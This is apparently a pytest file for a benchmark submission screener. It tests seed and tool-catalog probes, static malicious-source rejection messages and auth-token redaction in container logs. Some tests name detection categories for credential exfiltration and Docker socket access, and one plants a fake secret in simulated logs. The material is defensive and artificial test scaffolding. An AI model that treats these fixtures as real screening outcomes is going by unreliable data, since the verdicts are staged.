async def test_seed_probe_accepts_the_contract_acknowledgement(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_ack_run(calls, body='{"pairs": 1, "subjects": 0, "links": 0}'),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert not any(i.code == "seed-ack-invalid" for i in result.evidence)


def test_seed_evidence_never_exceeds_the_decision_bound() -> None:
    # A saturated decision plus a failure class plus an envelope sample would
    # otherwise build 17 records and raise before any verdict is submitted.
    saturated = ScreeningDecision(
        outcome=ScreeningOutcome.PASS,
        detail="",
        manifest_digest=CORE_ONLY_MANIFEST.digest,
        reason_code="health-ok",
        evidence=tuple(
            PolicyEvidence("stable-core", f"filler-{index}", "x") for index in range(16)
        ),
    )
    probe = gate_module._SeedProbe(
        False,
        "seed-memory-cap",
        "the harness exceeded the sandbox memory cap",
        usage=gate_module._SandboxUsage(412_000_000, 12_345, 536_870_912),
    )

    result = gate_module._with_seed_probe_evidence(saturated, probe)

    assert len(result.evidence) == 16
    codes = [item.code for item in result.evidence]
    assert codes[-2:] == ["seed-memory-cap", "seed-envelope-usage"]
    assert result.reason_code == "health-ok"


def _catalog_probe_run(
    calls: list[list[str]], *, forward: int | None, run_exit: int = 0
) -> Callable[..., Any]:
    """`_ok_run` whose harness forwards ``forward`` of the offered tools.

    It reads the staged ``/run`` body from the gateway state directory and
    appends what the real sidecar gateway would measure for the chat request
    the harness makes. ``forward=None`` forwards the whole catalog.
    """
    ok = _ok_run(calls)
    state: dict[str, Path] = {}

    async def run(
        args: list[str], *, stdin: Any = None, **kwargs: Any
    ) -> tuple[int, str]:
        if args[0] == "run":
            for index, arg in enumerate(args[:-1]):
                if arg == "-v" and args[index + 1].endswith(":/state"):
                    state["dir"] = Path(args[index + 1].rsplit(":", 1)[0])
        if args[0] == "exec" and "http://harness:8080/run" in args:
            calls.append(args)
            staged = args[args.index("http://harness:8080/run") + 2]
            assert staged == "@/state/tool-catalog-run.json"
            request = json.loads((state["dir"] / "tool-catalog-run.json").read_bytes())
            tools = request["tools"] if forward is None else request["tools"][:forward]
            body = json.dumps(
                {
                    "model": "openai/gpt-oss-20b",
                    "messages": [
                        {"role": "system", "content": request["system_prompt"]},
                        {"role": "user", "content": request["user_input"]},
                    ],
                    "tools": [{"type": "function", "function": t} for t in tools],
                }
            ).encode()
            with (state["dir"] / "model-requests").open("ab") as log:
                log.write(json.dumps(measure_model_request(body)).encode() + b"\n")
            if run_exit:
                return run_exit, "HTTP 500: boom"
            return 0, '{"answer": "ok", "tool_calls": []}'
        return await ok(args, stdin=stdin, **kwargs)

    return run


async def _screen_v18(gate: BuildGate, tarball: bytes):  # type: ignore[no-untyped-def]
    async with gate._client:
        return await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=18,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
        )


def _catalog_runs(calls: list[list[str]]) -> list[list[str]]:
    return [call for call in calls if "http://harness:8080/run" in call]


async def test_tool_catalog_probe_enforce_rejects_a_context_overflow(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(tool_catalog_probe_mode="enforce"),
        _catalog_probe_run(calls, forward=None),
        tarball=tarball,
    )
    result = await _screen_v18(gate, tarball)

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert result.reason_code == "tool-catalog-context-overflow"
    assert "131072-token context window" in result.detail
    assert "2000 tool definitions" in result.detail
    assert (
        reason_code_class("tool-catalog-context-overflow")
        == ReasonCodeClass.AGENT_FAULT
    )


async def test_tool_catalog_probe_shadow_records_an_overflow_without_failing(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(),  # shadow is the default
        _catalog_probe_run(calls, forward=None),
        tarball=tarball,
    )
    result = await _screen_v18(gate, tarball)

    assert result.outcome == ScreeningOutcome.PASS
    assert result.reason_code != "tool-catalog-context-overflow"
    codes = [item.code for item in result.evidence]
    assert "tool-catalog-context-overflow" in codes
    size = next(i for i in result.evidence if i.code == "tool-catalog-request-size")
    assert "2000 tools" in size.summary and "Groq" in size.summary


async def test_tool_catalog_probe_passes_when_the_run_fails(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    # A failed /run says nothing certain about the request size. The probe
    # still judges only what the gateway measured.
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(tool_catalog_probe_mode="enforce"),
        _catalog_probe_run(calls, forward=0, run_exit=22),
        tarball=tarball,
    )
    result = await _screen_v18(gate, tarball)

    assert result.outcome == ScreeningOutcome.PASS
    size = next(i for i in result.evidence if i.code == "tool-catalog-request-size")
    assert "/run failed" in size.summary


@pytest.mark.parametrize(
    ("mode", "bench_version"), [("off", 18), ("enforce", 17), ("shadow", 12)]
)
async def test_tool_catalog_probe_skips_when_off_or_before_v18(
    make_config: Callable[..., ScreenerConfig], mode: str, bench_version: int
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(tool_catalog_probe_mode=mode),
        _catalog_probe_run(calls, forward=None),
        tarball=tarball,
    )
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=bench_version,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert not _catalog_runs(calls)
    assert not any(i.code.startswith("tool-catalog-") for i in result.evidence)


def test_static_reject_detail_keeps_its_brackets_when_bounded() -> None:
    """Long paths drop whole trailing locations, never the closing brackets."""
    from ditto_screener.gate import static_malicious_source_detail
    from ditto_screener.policy import SourceReviewObservation

    evidence = [
        {"path": f"{'deep/' * 30}file_{index}.py", "line": index + 1, "category": "c"}
        for index in range(16)
    ]
    observation = SourceReviewObservation(
        ok=True,
        risk_level="high",
        finding_digest="ab" * 32,
        categories=("credential_exfiltration",),
        finding={"evidence": evidence},
    )
    detail = static_malicious_source_detail(observation)

    assert len(detail) <= 1000
    assert detail.startswith(
        "static safety check matched categories=[credential_exfiltration] locations=["
    )
    assert "]; remove or make the flagged code unreachable and resubmit" in detail
    assert "file_0.py:1" in detail


def test_static_reject_detail_omits_paths_with_list_delimiters() -> None:
    from ditto_screener.gate import static_malicious_source_detail
    from ditto_screener.policy import SourceReviewObservation

    observation = SourceReviewObservation(
        ok=True,
        risk_level="high",
        finding_digest="ab" * 32,
        categories=("docker_socket",),
        finding={
            "evidence": [
                {"path": "a,b.py", "line": 1, "category": "c"},
                {"path": "x]y.py", "line": 2, "category": "c"},
                {"path": "ok.py", "line": 3, "category": "c"},
            ]
        },
    )
    detail = static_malicious_source_detail(observation)
    assert "locations=[ok.py:3]" in detail
    assert "a,b.py" not in detail


@pytest.mark.asyncio
async def test_gate_injects_sends_redacts_and_clears_per_run_auth_token(
    make_config,  # type: ignore[no-untyped-def]
) -> None:
    calls: list[list[str]] = []
    secret = "screener-per-run-token-abcdef0123456789"

    async def fake_run(args: list[str], **_kwargs: object) -> tuple[int, str]:
        calls.append(list(args))
        if args and args[0] == "logs":
            return 0, f"leaked DITTOBENCH_ORACLE_AUTH_TOKEN={secret}"
        return 0, '{"status":"ok"}'

    cfg = make_config(
        smoke_env=(("DITTOBENCH_ORACLE_AUTH_TOKEN", "caller-override"),),
    )
    gate = _gate_with(cfg, fake_run, tarball=_valid_tar())
    gate._sidecar_auth_tokens["gw-1"] = secret

    result = await gate._start_harness(
        "img:test",
        "harness-1",
        gateway_container="gw-1",
        network="net-1",
        gateway_state_dir="/tmp/state",
        provider="platform",
        timeout=5.0,
    )
    assert result.passed

    run_cmd = next(c for c in calls if c and c[0] == "run")
    assert f"DITTOBENCH_ORACLE_AUTH_TOKEN={secret}" in run_cmd
    assert "DITTOBENCH_ORACLE_AUTH_TOKEN=caller-override" not in run_cmd

    exec_cmd = next(c for c in calls if c and c[0] == "exec")
    assert f"HARNESS_AUTH_TOKEN={secret}" in exec_cmd

    redacted = await gate._with_container_logs(
        f"probe failed echoing {secret}",
        harness_container="harness-1",
        gateway_container="gw-1",
    )
    assert secret not in redacted
    assert redacted.count("<redacted>") >= 2

    # Also verify detail redaction when Docker logs are empty (early return path).
    async def empty_logs(args: list[str], **_kwargs: object) -> tuple[int, str]:
        if args and args[0] == "logs":
            return 0, ""
        return 0, f"HTTP 401: {secret}"

    empty_gate = _gate_with(cfg, empty_logs, tarball=_valid_tar())
    empty_gate._sidecar_auth_tokens["gw-1"] = secret
    redacted_empty = await empty_gate._with_container_logs(
        f"detail echoing {secret}",
        harness_container="harness-1",
        gateway_container="gw-1",
    )
    assert secret not in redacted_empty
    assert "<redacted>" in redacted_empty

    _code, sidecar_out = await empty_gate._request_from_sidecar(
        "gw-1",
        "http://dittobench-harness:8080/run",
        payload={"case_id": "c1"},
        timeout=5.0,
    )
    assert secret not in sidecar_out
    assert "<redacted>" in sidecar_out

    await gate._teardown(
        "harness-1",
        "img:test",
        gateway_container="gw-1",
        network="net-1",
    )
    assert "gw-1" not in gate._sidecar_auth_tokens
